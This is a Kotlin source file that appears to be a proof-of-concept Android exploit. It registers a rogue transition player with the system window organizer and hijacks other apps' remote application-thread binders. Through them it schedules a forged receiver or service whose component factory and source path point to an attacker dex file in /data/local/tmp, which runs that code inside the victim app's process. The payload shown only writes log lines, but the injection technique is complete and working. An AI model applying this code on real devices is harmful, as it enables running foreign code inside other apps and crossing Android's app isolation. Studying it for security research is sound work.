@file:JvmName("_")

import android.app.Activity
import android.app.AppComponentFactory
import android.app.IActivityTaskManager
import android.app.Service
import android.content.BroadcastReceiver
import android.content.ComponentName
import android.content.ContentProvider
import android.content.Context
import android.content.Intent
import android.content.Intent.ACTION_BOOT_COMPLETED
import android.content.pm.ApplicationInfo
import android.content.pm.IPackageManager
import android.content.pm.ResolveInfo
import android.content.pm.ServiceInfo
import android.os.Binder
import android.os.IBinder
import android.os.Looper
import android.os.Process
import android.os.ServiceManager
import android.util.Log
import android.view.SurfaceControl
import android.window.ITransitionPlayer
import android.window.TransitionInfo
import android.window.TransitionRequestInfo
import kotlin.concurrent.thread


inline fun scene(label: String, match: Boolean = true, block: () -> Unit) {
    if (match) block()
}


@JvmName("main")
fun start(args: Array<String>) {
    Looper.prepareMainLooper()
    val woc = IActivityTaskManager.Stub.asInterface(ServiceManager.getService("activity_task")).windowOrganizerController
    woc.registerTransitionPlayer(object : ITransitionPlayer.Stub() {
        override fun onTransitionReady(transitionToken: IBinder, info: TransitionInfo, t: SurfaceControl.Transaction, finishT: SurfaceControl.Transaction) {
            t.apply()
            finishT.apply()
            woc.finishTransition(transitionToken, null)
        }

        override fun requestStartTransition(transitionToken: IBinder, request: TransitionRequestInfo) {
            thread {
                request.remoteTransition?.appThread?.let { remote ->
                    val intent = Intent(ACTION_BOOT_COMPLETED)
                    val receiverInfo = (IPackageManager.Stub.asInterface(ServiceManager.getService("package")).queryIntentReceivers(intent, null, 0, 0).list.first() as ResolveInfo).activityInfo.apply {
                        applicationInfo.appComponentFactory = ComponentFactory::class.qualifiedName
                        applicationInfo.sourceDir = "/data/local/tmp/_.dex"
                    }
                    Log.d("natsuki", "requestStartTransition() called with: remote = $remote")

                    scene("receiver", false) {
                        intent.component = ComponentName.unflattenFromString("winning/so.much")
                        remote.scheduleReceiver(intent, receiverInfo, null, 0, "", null, false, true, 0, 0, 0, "")
                    }


                    scene("service") {
                        val serviceInfo = ServiceInfo()
                        serviceInfo.applicationInfo = ApplicationInfo(receiverInfo.applicationInfo)
                        serviceInfo.name = "tired.of.winning"
                        remote.scheduleCreateService(Binder("Service"), serviceInfo, null, 0)
                    }
                }
            }
            woc.startTransition(transitionToken, null)
        }
    })
    Looper.loop()
}

class ComponentFactory : AppComponentFactory() {
    init {
        Log.e("natsuki", "processName:${Process.myProcessName()}")
    }

    override fun instantiateService(cl: ClassLoader, className: String, intent: Intent?) = object : Service() {
        override fun onCreate() {
            Log.d("natsuki", "tired of winning")
        }

        override fun onBind(intent: Intent?) = null
    }


    override fun instantiateReceiver(cl: ClassLoader, className: String, intent: Intent?) = object : BroadcastReceiver() {
        override fun onReceive(context: Context?, intent: Intent?) {
            Log.d("natsuki", "winning so much")
        }
    }
}
